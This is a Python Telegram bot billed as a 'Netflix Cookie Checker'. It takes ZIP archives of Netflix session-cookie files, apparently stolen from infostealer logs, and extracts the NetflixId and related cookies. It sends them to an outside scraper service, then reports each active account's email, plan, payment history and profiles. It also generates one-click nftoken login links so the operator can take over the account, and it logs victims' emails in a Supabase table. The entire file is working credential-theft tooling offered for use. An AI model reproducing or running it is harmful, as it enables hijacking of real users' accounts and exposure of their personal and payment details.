import os
import re
import json
import zipfile
import requests
import tempfile
import threading
from flask import Flask
from telegram.ext import Updater, MessageHandler, CommandHandler, CallbackQueryHandler, Filters
from telegram import ParseMode, InlineKeyboardButton, InlineKeyboardMarkup

# Flask app to keep port open on Render
flask_app = Flask(__name__)

@flask_app.route("/")
def home():
    return "Bot is running!"

def run_flask():
    flask_app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))

threading.Thread(target=run_flask, daemon=True).start()

BOT_TOKEN = os.environ["BOT_TOKEN"]
SCRAPE_URL = "https://netflix-checker-khwh.onrender.com/scrape"
WAKE_URL = "https://netflix-checker-khwh.onrender.com/withdraw?cookie=test"

COOKIE_KEYS = ["NetflixId", "SecureNetflixId", "nfvdid", "OptanonConsent"]

pending_sessions = {}
stop_flags = {}
SUPABASE_URL = os.environ.get("SUPABASE_URL", "")
SUPABASE_KEY = os.environ.get("SUPABASE_KEY", "")

def check_and_mark_email(email):
    try:
        if not email or email == "Unknown":
            return "NEW"

        email = email.strip().lower()

        headers = {
            "apikey": SUPABASE_KEY,
            "Authorization": f"Bearer {SUPABASE_KEY}",
            "Content-Type": "application/json"
        }

        # Check if email exists
        get_url = f"{SUPABASE_URL}/rest/v1/checked_emails?email=eq.{email}&select=count"
        resp = requests.get(get_url, headers=headers, timeout=10)
        data = resp.json()

        if data and len(data) > 0:
            # Exists - increment count
            current_count = data[0]["count"]
            new_count = current_count + 1
            patch_url = f"{SUPABASE_URL}/rest/v1/checked_emails?email=eq.{email}"
            requests.patch(
                patch_url,
                headers=headers,
                json={"count": new_count},
                timeout=10
            )
            return f"OLD x{new_count}"
        else:
            # New email - insert
            post_url = f"{SUPABASE_URL}/rest/v1/checked_emails"
            requests.post(
                post_url,
                headers=headers,
                json={"email": email, "count": 1},
                timeout=10
            )
            return "NEW"
    except Exception as e:
        return "NEW"
        
def wake_up_server():
    try:
        requests.get(WAKE_URL, timeout=60)
        return True
    except:
        return False

def extract_cookie_from_text(text):
    for line in text.splitlines():
        if "NetflixId" in line and "\t" in line:
            parts = line.split("\t")
            for i, part in enumerate(parts):
                if part.strip() == "NetflixId":
                    if i + 1 < len(parts):
                        value = parts[i + 1].strip()
                        if value:
                            cookie_str = f"NetflixId={value}"
                            for line2 in text.splitlines():
                                if "SecureNetflixId" in line2 and "\t" in line2:
                                    parts2 = line2.split("\t")
                                    for j, p in enumerate(parts2):
                                        if p.strip() == "SecureNetflixId":
                                            if j + 1 < len(parts2):
                                                cookie_str += f"; SecureNetflixId={parts2[j+1].strip()}"
                                            break
                            for line3 in text.splitlines():
                                if "nfvdid" in line3 and "\t" in line3:
                                    parts3 = line3.split("\t")
                                    for k, p in enumerate(parts3):
                                        if p.strip() == "nfvdid":
                                            if k + 1 < len(parts3):
                                                cookie_str += f"; nfvdid={parts3[k+1].strip()}"
                                            break
                            return cookie_str
    return ""

def parse_filename(filename):
    info = {
        "plan": None,
        "payments": None,
        "country": None,
        "skip": False
    }

    brackets = re.findall(r'\[([^\]]+)\]', filename)

    if not brackets:
        return info

    for b in brackets:
        b_lower = b.lower()

        payment_match = re.search(r'(\d+)\s*payment', b_lower)
        if payment_match:
            info["payments"] = int(payment_match.group(1))

        if b_lower in ["premium", "standard", "basic", "mobile", "standard with ads"]:
            info["plan"] = b.lower()

        if re.match(r'^[A-Z]{2}$', b):
            info["country"] = b

    if info["payments"] is not None and info["payments"] == 0:
        info["skip"] = True

    if brackets and info["plan"] is None:
        info["skip"] = True

    return info

def check_cookie(cookie_raw):
    try:
        response = requests.get(
            SCRAPE_URL,
            params={"cookie": cookie_raw},
            timeout=120
        )
        return response.json()
    except Exception as e:
        return {"error": str(e)}

def format_result(d, index, total, filename):
    base = "https://www.netflix.com"
    token = d.get("token", "")
    email = d.get("email", "Unknown")

    tag = check_and_mark_email(email)
    tag_emoji = "🆕" if tag == "NEW" else "🔁"

    msg = (
        f"🎬 <b>NETFLIX ACCOUNT {index}/{total}</b> 🎬\n"
        f"📄 <code>{filename}</code>\n"
        f"{tag_emoji} <b>{tag}</b>\n\n"
        f"🔴 <b>Status:</b> {d.get('status', 'Unknown')}\n"
        f"🌍 <b>Region:</b> {d.get('country', 'Unknown')}\n"
        f"🕐 <b>Member Since:</b> {d.get('member_since', 'Unknown')}\n"
        f"👑 <b>Plan:</b> {d.get('plan', 'Unknown')}\n"
        f"💳 <b>Payment:</b> {d.get('payment', 'Unknown')}\n"
        f"📧 <b>Email:</b> {d.get('email', 'Unknown')}\n"
        f"   {d.get('email_verified', 'Unknown')}\n"
        f"📱 <b>Phone:</b> {d.get('phone_verified', 'Unknown')}\n"
        f"👥 <b>Extra Members:</b> {d.get('extra_members', 'Unknown')}\n"
        f"🎭 <b>Profiles:</b> {d.get('profiles', 'Unknown')}\n"
        f"💰 <b>Last 3 Payments:</b> {d.get('payment_history', 'Unknown')}\n\n"
        f"⏰ <b>Expires:</b> {d.get('expires', 'Unknown')}"
    )

    buttons = None
    if token:
        buttons = InlineKeyboardMarkup([[
            InlineKeyboardButton("🖥 PC", url=f"{base}/account?nftoken={token}"),
            InlineKeyboardButton("📱 MOBILE", url=f"{base}/unsupported?nftoken={token}"),
            InlineKeyboardButton("📺 TV", url=f"{base}/tv9?nftoken={token}")
        ]])

    return msg, buttons

def process_files(context, chat_id, progress_msg, files_to_check):
    total = len(files_to_check)
    active = 0
    expired = 0
    errors = 0
    stop_flags[chat_id] = False

    # Send stop button message
    try:
        stop_msg = context.bot.send_message(
            chat_id=chat_id,
            text="🔴 <b>Checking in progress...</b>",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("🛑 Stop", callback_data=f"stop_{chat_id}")
            ]])
        )
    except:
        stop_msg = None

    for i, (txt_path, filename) in enumerate(files_to_check, 1):
        if stop_flags.get(chat_id):
            try:
                context.bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=progress_msg.message_id,
                    text=(
                        f"🛑 <b>Stopped by user!</b>\n\n"
                        f"📊 <b>Summary so far:</b>\n"
                        f"✅ Active: <b>{active}</b>\n"
                        f"❌ Expired: <b>{expired}</b>\n"
                        f"⚠️ Errors: <b>{errors}</b>\n"
                        f"📦 Checked: <b>{i-1}/{total}</b>"
                    ),
                    parse_mode=ParseMode.HTML,
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("🔄 Retry Same ZIP", callback_data=f"retry_{chat_id}")
                    ]])
                )
            except:
                pass
            # Delete stop button
            if stop_msg:
                try:
                    context.bot.delete_message(chat_id=chat_id, message_id=stop_msg.message_id)
                except:
                    pass
            return

        try:
            with open(txt_path, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read().strip()

            if not content:
                errors += 1
                continue

            cookie_raw = extract_cookie_from_text(content)

            if not cookie_raw:
                errors += 1
                continue

            if i % 5 == 0 or i == 1:
                try:
                    context.bot.edit_message_text(
                        chat_id=chat_id,
                        message_id=progress_msg.message_id,
                        text=(
                            f"⏳ Checking <b>{i}/{total}</b>...\n"
                            f"✅ Active: {active} | ❌ Expired: {expired} | ⚠️ Errors: {errors}"
                        ),
                        parse_mode=ParseMode.HTML
                    )
                except:
                    pass

            result = check_cookie(cookie_raw)

            if "error" in result:
                errors += 1
                continue

            status = result.get("status", "")
            if "Active" in status:
                active += 1
                # Only send message to chat for ACTIVE accounts
                try:
                    msg, buttons = format_result(result, i, total, filename)
                    context.bot.send_message(
                        chat_id=chat_id,
                        text=msg,
                        parse_mode=ParseMode.HTML,
                        disable_web_page_preview=True,
                        reply_markup=buttons
                    )
                except Exception as format_err:
                    pass  # silently skip formatting errors, already counted as active
            else:
                expired += 1
                # Expired - don't send to chat, just count it

        except Exception as e:
            errors += 1
            continue

    # Delete stop button message
    if stop_msg:
        try:
            context.bot.delete_message(chat_id=chat_id, message_id=stop_msg.message_id)
        except:
            pass

    # Final summary with retry button at the very end
    try:
        context.bot.edit_message_text(
            chat_id=chat_id,
            message_id=progress_msg.message_id,
            text=(
                f"✅ <b>Checking Complete!</b>\n\n"
                f"📊 <b>Final Summary:</b>\n"
                f"✅ Active: <b>{active}</b>\n"
                f"❌ Expired: <b>{expired}</b>\n"
                f"⚠️ Errors: <b>{errors}</b>\n"
                f"📦 Total Checked: <b>{total}</b>"
            ),
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("🔄 Retry Same ZIP", callback_data=f"retry_{chat_id}")
            ]])
        )
    except:
        pass

def handle_start(update, context):
    update.message.reply_text(
        "👋 <b>Netflix Cookie Checkerv617 Bot</b>\n\n"
        "📦 Just send me a <b>ZIP file</b> containing Netflix cookie .txt files\n"
        "I will check each account automatically!\n\n"
        "✅ Shows: Status, Plan, Payment, Email, Profiles and more!",
        parse_mode=ParseMode.HTML
    )

def handle_document(update, context):
    doc = update.message.document

    if not doc.file_name.lower().endswith(".zip"):
        return

    chat_id = update.message.chat_id

    wake_msg = context.bot.send_message(
        chat_id=chat_id,
        text="⏳ <b>Waking up server...</b>\nPlease wait 30-60 seconds...",
        parse_mode=ParseMode.HTML
    )

    wake_up_server()

    context.bot.edit_message_text(
        chat_id=chat_id,
        message_id=wake_msg.message_id,
        text="✅ <b>Server is awake!</b>\n📦 Downloading ZIP...",
        parse_mode=ParseMode.HTML
    )

    try:
        file = context.bot.get_file(doc.file_id)
        tmpdir = tempfile.mkdtemp()
        zip_path = os.path.join(tmpdir, "cookies.zip")
        file.download(zip_path)

        with zipfile.ZipFile(zip_path, 'r') as zip_ref:
            zip_ref.extractall(tmpdir)

        all_files = []
        for root, dirs, files in os.walk(tmpdir):
            for f in files:
                if f.lower().endswith(".txt"):
                    all_files.append((os.path.join(root, f), f))

        valid_files = []
        skipped = 0
        plans_found = set()
        countries_found = set()

        for txt_path, filename in all_files:
            info = parse_filename(filename)
            if info["skip"]:
                skipped += 1
                continue
            valid_files.append((txt_path, filename, info))
            if info["plan"]:
                plans_found.add(info["plan"])
            if info["country"]:
                countries_found.add(info["country"])

        total_valid = len(valid_files)

        if total_valid == 0:
            context.bot.send_message(
                chat_id=chat_id,
                text=f"❌ No valid cookies found!\n⏭ Skipped <b>{skipped}</b> files (0 payments or no plan).",
                parse_mode=ParseMode.HTML
            )
            return

        pending_sessions[chat_id] = {
            "valid_files": valid_files,
            "tmpdir": tmpdir,
            "skipped": skipped,
            "plans": list(plans_found),
            "countries": list(countries_found)
        }

        plans_str = ", ".join([p.title() for p in plans_found]) if plans_found else "Mixed"
        countries_str = ", ".join(sorted(countries_found)) if countries_found else "Mixed"

        summary = (
            f"📊 <b>ZIP Summary:</b>\n\n"
            f"✅ Valid files: <b>{total_valid}</b>\n"
            f"⏭ Skipped: <b>{skipped}</b> (0 payments or no plan)\n"
            f"👑 Plans: <b>{plans_str}</b>\n"
            f"🌍 Countries: <b>{countries_str}</b>\n\n"
            f"Do you want to filter by Plan/Country?"
        )

        buttons = InlineKeyboardMarkup([[
            InlineKeyboardButton("✅ Yes, Filter", callback_data=f"filter_yes_{chat_id}"),
            InlineKeyboardButton("❌ No, Check All", callback_data=f"filter_no_{chat_id}")
        ]])

        context.bot.send_message(
            chat_id=chat_id,
            text=summary,
            parse_mode=ParseMode.HTML,
            reply_markup=buttons
        )

    except zipfile.BadZipFile:
        context.bot.send_message(
            chat_id=chat_id,
            text="❌ Invalid ZIP file!",
            parse_mode=ParseMode.HTML
        )
    except Exception as e:
        context.bot.send_message(
            chat_id=chat_id,
            text=f"❌ Error: {str(e)}",
            parse_mode=ParseMode.HTML
        )

def filter_files(session, plan, country):
    valid_files = session["valid_files"]
    result = []
    for txt_path, filename, info in valid_files:
        if plan != "all" and info["plan"] and info["plan"] != plan:
            continue
        if country and country != "all" and info["country"] and info["country"] != country:
            continue
        result.append((txt_path, filename))
    return result

def handle_callback(update, context):
    query = update.callback_query
    query.answer()
    chat_id = query.message.chat_id
    data = query.data

    # Stop checking
    if data.startswith("stop_"):
        stop_flags[chat_id] = True
        query.edit_message_text(
            "🛑 <b>Stopping after current check...</b>",
            parse_mode=ParseMode.HTML
        )
        return

    # Retry same ZIP
    if data.startswith("retry_"):
        session = pending_sessions.get(chat_id)
        if not session:
            query.edit_message_text("❌ Session expired. Send ZIP again.")
            return

        plans = session.get("plans", [])
        countries = session.get("countries", [])
        plans_str = ", ".join([p.title() for p in plans]) if plans else "Mixed"
        countries_str = ", ".join(sorted(countries)) if countries else "Mixed"

        summary = (
            f"📊 <b>ZIP Summary:</b>\n\n"
            f"✅ Valid files: <b>{len(session['valid_files'])}</b>\n"
            f"⏭ Skipped: <b>{session.get('skipped', 0)}</b>\n"
            f"👑 Plans: <b>{plans_str}</b>\n"
            f"🌍 Countries: <b>{countries_str}</b>\n\n"
            f"Do you want to filter by Plan/Country?"
        )

        buttons = InlineKeyboardMarkup([[
            InlineKeyboardButton("✅ Yes, Filter", callback_data=f"filter_yes_{chat_id}"),
            InlineKeyboardButton("❌ No, Check All", callback_data=f"filter_no_{chat_id}")
        ]])

        query.edit_message_text(
            summary,
            parse_mode=ParseMode.HTML,
            reply_markup=buttons
        )
        return

    session = pending_sessions.get(chat_id)
    if not session:
        query.edit_message_text("❌ Session expired. Please send ZIP again.")
        return

    if data.startswith("filter_no_"):
        files_to_check = [(f[0], f[1]) for f in session["valid_files"]]
        query.edit_message_text(
            f"✅ Checking all <b>{len(files_to_check)}</b> cookies...",
            parse_mode=ParseMode.HTML
        )
        progress_msg = context.bot.send_message(
            chat_id=chat_id,
            text="⏳ Starting...",
            parse_mode=ParseMode.HTML
        )
        threading.Thread(
            target=process_files,
            args=(context, chat_id, progress_msg, files_to_check)
        ).start()

    elif data.startswith("filter_yes_"):
        plans = session.get("plans", [])
        if not plans:
            query.edit_message_text("No plan info found. Checking all...")
            files_to_check = [(f[0], f[1]) for f in session["valid_files"]]
            progress_msg = context.bot.send_message(
                chat_id=chat_id,
                text="⏳ Starting...",
                parse_mode=ParseMode.HTML
            )
            threading.Thread(
                target=process_files,
                args=(context, chat_id, progress_msg, files_to_check)
            ).start()
            return

        buttons = []
        row = []
        for plan in plans:
            row.append(InlineKeyboardButton(plan.title(), callback_data=f"plan_{plan}_{chat_id}"))
            if len(row) == 2:
                buttons.append(row)
                row = []
        if row:
            buttons.append(row)
        buttons.append([InlineKeyboardButton("👑 All Plans", callback_data=f"plan_all_{chat_id}")])

        query.edit_message_text(
            "👑 <b>Select Plan:</b>",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(buttons)
        )

    elif data.startswith("plan_"):
        parts = data.split("_")
        plan = parts[1]
        session["selected_plan"] = plan

        countries = session.get("countries", [])
        if not countries:
            files_to_check = filter_files(session, plan, None)
            query.edit_message_text(
                f"✅ Checking <b>{len(files_to_check)}</b> cookies\n👑 Plan: <b>{plan.title()}</b>",
                parse_mode=ParseMode.HTML
            )
            progress_msg = context.bot.send_message(
                chat_id=chat_id,
                text="⏳ Starting...",
                parse_mode=ParseMode.HTML
            )
            threading.Thread(
                target=process_files,
                args=(context, chat_id, progress_msg, files_to_check)
            ).start()
            return

        buttons = []
        row = []
        for country in sorted(countries):
            row.append(InlineKeyboardButton(country, callback_data=f"country_{country}_{chat_id}"))
            if len(row) == 4:
                buttons.append(row)
                row = []
        if row:
            buttons.append(row)
        buttons.append([InlineKeyboardButton("🌍 All Countries", callback_data=f"country_all_{chat_id}")])

        query.edit_message_text(
            f"🌍 <b>Select Country</b> (Plan: {plan.title()}):",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(buttons)
        )

    elif data.startswith("country_"):
        parts = data.split("_")
        country = parts[1]
        plan = session.get("selected_plan", "all")

        files_to_check = filter_files(session, plan, country)

        query.edit_message_text(
            f"✅ Checking <b>{len(files_to_check)}</b> cookies\n"
            f"👑 Plan: <b>{plan.title()}</b>\n"
            f"🌍 Country: <b>{country.upper()}</b>",
            parse_mode=ParseMode.HTML
        )
        progress_msg = context.bot.send_message(
            chat_id=chat_id,
            text="⏳ Starting...",
            parse_mode=ParseMode.HTML
        )
        threading.Thread(
            target=process_files,
            args=(context, chat_id, progress_msg, files_to_check)
        ).start()

def handle_message(update, context):
    chat_id = update.message.chat_id
    session = pending_sessions.get(chat_id)
    if not session or "selected_plan" not in session:
        return

    text = update.message.text.strip().upper()
    countries_input = [c.strip() for c in text.split(",")]
    plan = session.get("selected_plan", "all")

    files_to_check = []
    for txt_path, filename, info in session["valid_files"]:
        if plan != "all" and info["plan"] and info["plan"] != plan:
            continue
        if info["country"] in countries_input:
            files_to_check.append((txt_path, filename))

    update.message.reply_text(
        f"✅ Checking <b>{len(files_to_check)}</b> cookies\n"
        f"👑 Plan: <b>{plan.title()}</b>\n"
        f"🌍 Countries: <b>{', '.join(countries_input)}</b>",
        parse_mode=ParseMode.HTML
    )
    progress_msg = context.bot.send_message(
        chat_id=chat_id,
        text="⏳ Starting...",
        parse_mode=ParseMode.HTML
    )
    threading.Thread(
        target=process_files,
        args=(context, chat_id, progress_msg, files_to_check)
    ).start()

updater = Updater(token=BOT_TOKEN)
dp = updater.dispatcher
dp.add_handler(CommandHandler("start", handle_start))
dp.add_handler(MessageHandler(Filters.document, handle_document))
dp.add_handler(CallbackQueryHandler(handle_callback))
dp.add_handler(MessageHandler(Filters.text & ~Filters.command, handle_message))
updater.start_polling()
updater.idle()
